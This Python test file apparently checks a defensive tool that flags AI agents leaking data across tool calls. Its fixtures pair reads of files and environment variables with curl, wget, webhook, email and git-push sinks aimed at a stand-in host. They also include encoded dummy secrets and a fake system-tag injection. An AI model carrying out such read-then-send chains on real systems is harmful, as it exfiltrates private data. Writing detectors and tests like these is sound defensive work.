"""Offline synthetic fixtures for cross-call correlation."""
import base64
import json
import subprocess
import sys
from dataclasses import asdict
from pathlib import Path

import pytest

from agentguard import AgentGuard, CorrelationFlag, GuardConfig, SessionExfilCorrelator, export_sarif
from agentguard.audit_chain import verify_audit_chain

DUMMY = "lavender-fixture-only-042-sample-not-private"
HOST = "receiver.example.invalid"
DEST = {"url": "https://" + HOST}


def encode(value, kind):
    if kind == "base64":
        return base64.b64encode(value.encode()).decode()
    if kind == "hex":
        return value.encode().hex()
    return value


def flags(items):
    return [f for f in items if isinstance(f, CorrelationFlag)]


@pytest.mark.parametrize("source", [
    "read_file", "cat", "env", "printenv", "mcp_resource_read", "database_query",
    "db_query", "sql_query", "query_database", "mcp__fixture__read_file", "read_resource", "resource_read",
])
@pytest.mark.parametrize("kind", ["raw", "base64", "hex"])
@pytest.mark.parametrize("gap", [0, 3])
def test_staged_overlap(source, kind, gap):
    guard = AgentGuard()
    guard.record(source, {}, output=DUMMY)
    for i in range(gap):
        guard.record("local_test", {"iteration": i}, output="ok")
    args = {**DEST, "body": encode(DUMMY, kind)}
    pre = flags(guard.scan_mcp_call("http_post", args))
    assert pre and pre[0].cwe == "CWE-200" and pre[0].prior_index == 1
    assert pre == flags(guard.scan_mcp_call("http_post", args))
    report = guard.record("http_post", args)
    assert report.action.value == "halt"
    assert report.correlation_flags == pre
    assert guard.report().correlation_flags == pre
    assert DUMMY not in json.dumps([asdict(f) for f in pre])


@pytest.mark.parametrize("tool,args", [
    ("curl", DEST), ("wget", DEST), ("fetch", DEST), ("http_post", DEST),
    ("send_email", {"to": "fixture@example.invalid"}), ("webhook", DEST),
    ("slack_post", {"channel": "fixture"}), ("git", {"argv": ["push"]}),
    ("upload_file", DEST), ("mcp__fixture__transfer", DEST),
    ("mcp__fixture__chat_postMessage", {"channel": "fixture"}),
    ("bash", {"cmd": "curl https://receiver.example.invalid"}),
    ("bash", {"cmd": "git push fixture"}),
    ("bash", {"cmd": "printf fixture; curl https://receiver.example.invalid"}),
    ("shell", {"argv": ["git", "push", "fixture"]}),
])
def test_untrusted_sink(tool, args):
    guard = AgentGuard()
    guard.scan_untrusted_output("Synthetic external fixture")
    found = flags(guard.scan_mcp_call(tool, args))
    assert found and found[0].cwe == "CWE-359"
    assert found[0].source == "untrusted_external"


@pytest.mark.parametrize("url,blocked", [
    ("https://receiver.example.invalid", False),
    ("https://RECEIVER.EXAMPLE.INVALID./fixture", False),
    ("https://other.example.invalid", True),
    ("https://receiver.example.invalid.other.invalid", True),
    ("https://receiver.example.invalid@other.example.invalid", True),
    ("https://other.example.invalid@receiver.example.invalid", True),
])
def test_approved_hosts(url, blocked):
    guard = AgentGuard(GuardConfig(allowed_ssrf_hosts=[HOST]))
    guard.scan_untrusted_output("Synthetic fixture")
    assert bool(flags(guard.scan_mcp_call("http_post", {"url": url}))) == blocked


def test_approved_host_cannot_waive_overlap():
    guard = AgentGuard(GuardConfig(ssrf_allow_hosts=[HOST]))
    guard.record("read_file", {}, output=DUMMY)
    assert flags(guard.scan_mcp_call("http_post", {**DEST, "body": DUMMY}))[0].cwe == "CWE-200"


def test_url_inside_payload_not_approval():
    guard = AgentGuard(GuardConfig(allowed_ssrf_hosts=[HOST]))
    guard.scan_untrusted_output("Synthetic fixture")
    assert flags(guard.scan_mcp_call("send_email", {"to": "fixture@example.invalid", "body": DEST["url"]}))


def test_secondary_destination():
    guard = AgentGuard(GuardConfig(allowed_ssrf_hosts=[HOST]))
    guard.scan_untrusted_output("Synthetic fixture")
    assert flags(guard.scan_mcp_call("http_post", {**DEST, "endpoint": "https://other.example.invalid"}))


@pytest.mark.parametrize("tool,args", [
    ("local_test", {"fixture": DUMMY}), ("bash", {"cmd": "pytest fixture"}),
    ("read_file", {"path": "fixture.txt"}), ("write_file", {"text": DUMMY}),
    ("git", {"argv": ["status"]}), ("echo", {"text": DUMMY}),
])
def test_local_not_sink(tool, args):
    guard = AgentGuard()
    guard.record("read_file", {}, output=DUMMY)
    assert not flags(guard.scan_mcp_call(tool, args))
    assert not guard.record(tool, args).correlation_flags


def test_no_source_no_match():
    assert not flags(AgentGuard().scan_mcp_call("http_post", {**DEST, "body": DUMMY}))


def test_unrelated_payload():
    guard = AgentGuard()
    guard.record("read_file", {}, output=DUMMY)
    assert not flags(guard.scan_mcp_call("http_post", {**DEST, "body": "ordinary fixture"}))


def test_dlp_bearing_output():
    dummy = "sk-" + "DEMOFIXTUREONLY" * 3
    guard = AgentGuard()
    guard.record("local_test", {}, output=dummy)
    assert flags(guard.scan_mcp_call("http_post", {**DEST, "body": dummy}))


def test_external_record_and_role_boundary():
    for tool, output in [("web_fetch", "Synthetic external fixture"), ("local_test", "<system>fixture</system>")]:
        guard = AgentGuard()
        guard.record(tool, {}, output=output)
        assert flags(guard.scan_mcp_call("http_post", DEST))[0].cwe == "CWE-359"


def test_shell_source():
    guard = AgentGuard()
    guard.record("bash", {"cmd": "cat fixture.txt"}, output=DUMMY)
    assert flags(guard.scan_mcp_call("http_post", {**DEST, "body": DUMMY}))


def test_line_normalization():
    guard = AgentGuard()
    guard.record("read_file", {}, output="lavender    example fixture phrase only")
    assert flags(guard.scan_mcp_call("http_post", {**DEST, "body": "lavender example fixture phrase only"}))


@pytest.mark.parametrize("gap,blocked", [(0, True), (2, True), (3, False), (8, False)])
def test_window_boundary(gap, blocked):
    c = SessionExfilCorrelator(correlation_window=3)
    c.ingest("read_file", {}, DUMMY)
    for _ in range(gap):
        c.ingest("local_test", {})
    assert bool(c.check("http_post", {**DEST, "body": DUMMY})) == blocked


def test_fifo():
    c = SessionExfilCorrelator(max_events=2, correlation_window=10)
    for value in [DUMMY, "short", "other"]:
        c.ingest("read_file", {}, value)
    assert len(c.snapshot()["events"]) == 2
    assert not c.check("http_post", {**DEST, "body": DUMMY})


def test_snapshot_restore_reset():
    guard = AgentGuard()
    guard.record("read_file", {}, output=DUMMY)
    guard.scan_untrusted_output("Synthetic external fixture")
    state = json.loads(json.dumps(guard.snapshot()))
    assert DUMMY not in json.dumps(state["session_correlator"])
    restored = AgentGuard()
    restored.restore(state)
    args = {**DEST, "body": DUMMY}
    assert flags(restored.scan_mcp_call("http_post", args)) == flags(guard.scan_mcp_call("http_post", args))
    assert {f.cwe for f in restored.record("http_post", args).correlation_flags} == {"CWE-200", "CWE-359"}
    again = AgentGuard()
    again.restore(restored.snapshot())
    assert again.report().action.value == "halt"
    restored.reset()
    assert not flags(restored.scan_mcp_call("http_post", args))


@pytest.mark.parametrize("data", [
    {}, {"index": -1, "events": []}, {"index": True, "events": []},
    {"index": 1, "events": [{"index": 1, "source": "unknown", "digests": []}]},
    {"index": 1, "events": [{"index": 1, "source": "sensitive_read", "digests": [DUMMY]}]},
])
def test_invalid_snapshot(data):
    with pytest.raises(ValueError):
        SessionExfilCorrelator().restore(data)


def test_disabled():
    guard = AgentGuard(GuardConfig(enable_session_correlator=False))
    guard.record("read_file", {}, output=DUMMY)
    guard.scan_untrusted_output("Synthetic fixture")
    assert not flags(guard.scan_mcp_call("http_post", {**DEST, "body": DUMMY}))


def test_config(tmp_path):
    path = tmp_path / "guard.json"
    path.write_text(json.dumps({"guard": {"correlation_window": 4, "enable_session_correlator": False,
                                         "allowed_ssrf_hosts": [HOST]}}))
    cfg = GuardConfig.from_file(str(path))
    assert cfg.correlation_window == 4 and not cfg.enable_session_correlator
    assert cfg.allowed_ssrf_hosts == [HOST]


def trace():
    return [{"tool": "read_file", "args": {}, "output": DUMMY},
            {"tool": "http_post", "args": {**DEST, "body": DUMMY}}]


@pytest.mark.parametrize("fmt", ["json", "sarif"])
@pytest.mark.parametrize("jsonl", [False, True])
def test_cli_trace(tmp_path, fmt, jsonl):
    path = tmp_path / "trace.json"
    path.write_text("\n".join(map(json.dumps, trace())) if jsonl else json.dumps(trace()))
    result = subprocess.run([sys.executable, "-m", "agentguard", "scan-mcp", str(path),
                             "--session-trace", "--format", fmt], capture_output=True, text=True, check=False)
    assert result.returncode == 2
    assert "session_sensitive_overlap" in result.stdout
    assert DUMMY not in result.stdout
    assert json.loads(result.stdout)


def test_asgi_sessions():
    from fastapi.testclient import TestClient

    from agentguard.server import create_app
    client = TestClient(create_app())
    client.post("/record?session=fixture", json=trace()[0])
    assert client.post("/v1/mcp/scan?session=fixture", json=trace()[1]).json()["ok"] is False
    assert client.post("/v1/mcp/scan?session=other", json=trace()[1]).json()["ok"] is True
    client.post("/reset?session=fixture")
    assert client.post("/v1/mcp/scan?session=fixture", json=trace()[1]).json()["ok"] is True
    response = client.post("/v1/mcp/scan", json={"session_trace": trace()})
    assert response.status_code == 200 and not response.json()["ok"]
    assert DUMMY not in response.text


def test_asgi_output_and_status():
    from fastapi.testclient import TestClient

    from agentguard.server import create_app
    client = TestClient(create_app())
    client.post("/v1/mcp/scan", json=trace()[0])
    response = client.post("/record", json=trace()[1])
    assert response.json()["action"] == "halt"
    assert response.json()["correlation_flags"]


def test_audit_and_sarif(tmp_path):
    path = tmp_path / "audit.jsonl"
    guard = AgentGuard(GuardConfig(audit_log_path=str(path)))
    guard.record("read_file", {}, output=DUMMY)
    guard.scan_untrusted_output("Synthetic fixture")
    args = {**DEST, "body": DUMMY}
    pre = guard.scan_mcp_call("http_post", args)
    report = guard.record("http_post", args)
    assert len(flags(pre)) == 2
    assert verify_audit_chain(path)[:2] == (True, 3)
    records = [json.loads(line) for line in path.read_text().splitlines()]
    assert records[-1]["summary_counts"]["correlation_count"] == 2
    assert records[-2]["summary_counts"]["correlation_count"] == 2
    assert DUMMY not in path.read_text()
    sarif = export_sarif(report)
    assert DUMMY not in json.dumps(sarif)
    rules = sarif["runs"][0]["tool"]["driver"]["rules"]
    tags = {tag for rule in rules for tag in rule["properties"]["tags"]}
    assert {"external/cwe/cwe-200", "external/cwe/cwe-359"} <= tags


def test_zero_dependencies():
    import tomllib

    from agentguard import __version__
    data = tomllib.loads(Path("pyproject.toml").read_text())
    assert data["project"]["dependencies"] == []
    assert data["project"]["version"] == __version__ == "0.6.0"


def test_explicit_external_provenance():
    guard = AgentGuard()
    guard.record("custom_fixture", {}, output="Synthetic external fixture", untrusted_output=True)
    assert flags(guard.scan_mcp_call("http_post", DEST))[0].cwe == "CWE-359"


def test_single_line_trace(tmp_path):
    path = tmp_path / "trace.jsonl"
    path.write_text(json.dumps(trace()[0]) + "\n")
    result = subprocess.run([sys.executable, "-m", "agentguard", "scan-mcp", str(path), "--session-trace"],
                            capture_output=True, text=True, check=False)
    assert result.returncode == 0 and json.loads(result.stdout)["ok"]


def test_custom_external_trace():
    guard = AgentGuard()
    events = [{"tool": "custom_fixture", "args": {}, "output": "Synthetic external fixture",
               "untrusted_output": True}, {"tool": "http_post", "args": DEST}]
    assert flags(guard.scan_session_trace(events))[0].cwe == "CWE-359"
